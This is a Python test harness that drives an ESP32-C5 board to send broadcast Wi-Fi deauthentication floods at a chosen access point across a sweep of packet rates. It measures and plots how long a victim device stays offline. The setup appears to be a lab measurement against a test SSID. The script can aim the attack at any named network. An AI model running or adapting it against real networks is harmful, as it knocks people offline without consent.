"""Quantified control sweep: request several deauth rates (pps) against the
same AP, measure the victim's outage, and plot effect vs requested rate.

Usage:
  python tools/jam_rate_sweep.py --victim-port COM9 --dut-port COM4 \
      --ssid JAMTEST --rates 10,25,50,100,200,5000 --attack 10

5000 means "max physical rate" (the firmware clamps the cap at 5000).
Outputs under esp32-c5/test/host/out/rate-<ts>/:
  sweep.csv, sweep.png, config.json
"""
import argparse
import csv
import json
import os
import re
import sys
import time

import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from jam_effect_viz import DtrSafeSerial, parse_ap  # noqa: E402

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT = os.path.join(BASE, "esp32-c5", "test", "host", "out")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--victim-port", default="COM9")
    ap.add_argument("--dut-port", default="COM4")
    ap.add_argument("--ssid", default="JAMTEST")
    ap.add_argument("--rates", default="10,25,50,100,200,5000")
    ap.add_argument("--attack", type=int, default=10)
    ap.add_argument("--recovery", type=int, default=10)
    args = ap.parse_args()
    rates = [int(x) for x in args.rates.split(",") if x.strip()]

    sess = time.strftime("rate-%Y%m%dT%H%M%S")
    sdir = os.path.join(OUT, sess)
    os.makedirs(sdir, exist_ok=True)

    v = DtrSafeSerial(args.victim_port)
    d = DtrSafeSerial(args.dut_port)
    v.read(8192); d.read(8192)
    buf = b""
    samples = []
    t0 = time.time()

    def poll():
        nonlocal buf
        buf += v.read(8192)
        while b"\n" in buf:
            line, buf = buf.split(b"\n", 1)
            line = line.strip().decode("utf-8", "ignore")
            if not line.startswith("CSV,"):
                continue
            p = line.split(",")
            if len(p) < 10:
                continue
            try:
                samples.append({
                    "t": time.time() - t0, "up": int(p[2]), "ch": int(p[3]),
                    "rssi": int(p[4]), "loss": int(p[5]), "avg": int(p[6]),
                    "max": int(p[7]), "drop": int(p[8]), "reason": int(p[9]),
                })
            except ValueError:
                continue

    def dut(cmd, wait=0.25):
        d.write_line(cmd)
        time.sleep(wait)
        return d.read(16384).decode("utf-8", "ignore")

    def wait_up(timeout=30):
        end = time.time() + timeout
        while time.time() < end:
            poll()
            if samples and samples[-1]["up"] == 1:
                return True
            time.sleep(0.1)
        return False

    def pump(seconds):
        end = time.time() + seconds
        while time.time() < end:
            poll()
            time.sleep(0.05)

    print("[scan] ...", flush=True)
    dut("scan", 0.2)
    text = ""
    end = time.time() + 35
    while time.time() < end:
        poll()
        text += d.read(8192).decode("utf-8", "ignore")
        if "APs" in text:
            break
        time.sleep(0.2)
    ls = dut("ls", 1.0)
    apinfo = parse_ap(ls, args.ssid)
    if not apinfo:
        raise SystemExit("SSID not found:\n" + ls)
    print("AP", apinfo, flush=True)
    dut("band 24" if apinfo["band"] == "2.4GHz" else "band 5")
    dut(f"ch {apinfo['ch']}")
    dut(f"sel {apinfo['idx']}")
    dut("mode broadcast")

    rows = []
    for pps in rates:
        print(f"[run] requested {pps} pps", flush=True)
        if not wait_up(25):
            print("  victim not up, skip", flush=True)
            continue
        pump(3)
        start_drop = samples[-1]["drop"] if samples else 0
        a0 = time.time() - t0
        log = dut(f"start {args.attack} {pps}", 0.4)
        end = time.time() + args.attack + 2
        while time.time() < end:
            poll()
            log += d.read(8192).decode("utf-8", "ignore")
            time.sleep(0.05)
        a1 = time.time() - t0
        dut("stop", 0.3)
        s1 = time.time() - t0
        pump(args.recovery)
        win = [s for s in samples if a0 <= s["t"] <= a1]
        off = sum(1 for s in win if s["up"] == 0)
        off_pct = 100.0 * off / max(1, len(win))
        drops = (samples[-1]["drop"] - start_drop) if samples else 0
        # recovery: time from stop until the first up=1 sample
        rec = None
        for s in samples:
            if s["t"] >= s1 and s["up"] == 1:
                rec = s["t"] - s1
                break
        actual = re.findall(r"avg_pps=(\d+)", log)
        actual_pps = int(actual[-1]) if actual else 0
        rows.append({"requested_pps": pps, "actual_pps": actual_pps,
                     "offline_pct": round(off_pct, 1), "drops": drops,
                     "recovery_s": None if rec is None else round(rec, 1),
                     "attack_samples": len(win)})
        print("  ->", rows[-1], flush=True)
        # wait for recovery before the next run
        wait_up(25)

    v.close(); d.close()
    with open(os.path.join(sdir, "sweep.csv"), "w", newline="", encoding="utf-8") as f:
        wr = csv.DictWriter(f, fieldnames=["requested_pps", "actual_pps", "offline_pct",
                                           "drops", "recovery_s", "attack_samples"])
        wr.writeheader(); wr.writerows(rows)
    json.dump({"ap": apinfo, "ports": [args.victim_port, args.dut_port],
               "attack_s": args.attack, "rates": rates},
              open(os.path.join(sdir, "config.json"), "w", encoding="utf-8"),
              ensure_ascii=False, indent=2)
    plot(rows, os.path.join(sdir, "sweep.png"))
    print("done ->", sdir, flush=True)


def plot(rows, dest):
    if not rows:
        raise SystemExit("no rows")
    labels = [str(r["requested_pps"]) for r in rows]
    x = list(range(len(rows)))
    fig, (ax1, ax2) = plt.subplots(2, 1, figsize=(12, 7.5), dpi=120,
                                   gridspec_kw={"height_ratios": [2, 1]})
    fig.patch.set_facecolor("#0d1117")
    for a in (ax1, ax2):
        a.set_facecolor("#0d1117"); a.tick_params(colors="#9aa4b2")
        for sp in a.spines.values():
            sp.set_color("#30363d")
        a.grid(color="#21262d", linewidth=0.7)

    ax1.bar(x, [r["offline_pct"] for r in rows], color="#ff4d4f", alpha=0.75,
            label="victim offline % during attack")
    ax1.set_xticks(x); ax1.set_xticklabels(labels)
    ax1.set_ylim(0, 110)
    ax1.set_ylabel("offline %", color="#e6edf3")
    ax1.set_xlabel("requested pps", color="#e6edf3")
    ax1.set_title("Quantified control — deauth rate vs victim outage (fixed 10 s)",
                  color="#e6edf3", fontsize=13)
    for i, r in enumerate(rows):
        ax1.text(i, r["offline_pct"] + 2, f'{r["offline_pct"]:.0f}%\n'
                 f'drop +{r["drops"]}', color="#e6edf3", ha="center", fontsize=9)
    ax1.legend(facecolor="#161b22", edgecolor="#30363d", labelcolor="#e6edf3")

    ax2.plot(x, [r["requested_pps"] for r in rows], "o--", color="#58a6ff",
             label="requested pps")
    ax2.plot(x, [r["actual_pps"] for r in rows], "s-", color="#3fb950",
             label="measured avg pps")
    ax2.set_xticks(x); ax2.set_xticklabels(labels)
    ax2.set_ylabel("pps", color="#e6edf3")
    ax2.set_xlabel("requested pps", color="#e6edf3")
    ax2.legend(facecolor="#161b22", edgecolor="#30363d", labelcolor="#e6edf3")
    fig.tight_layout()
    fig.savefig(dest, facecolor=fig.get_facecolor())
    plt.close(fig)


if __name__ == "__main__":
    main()
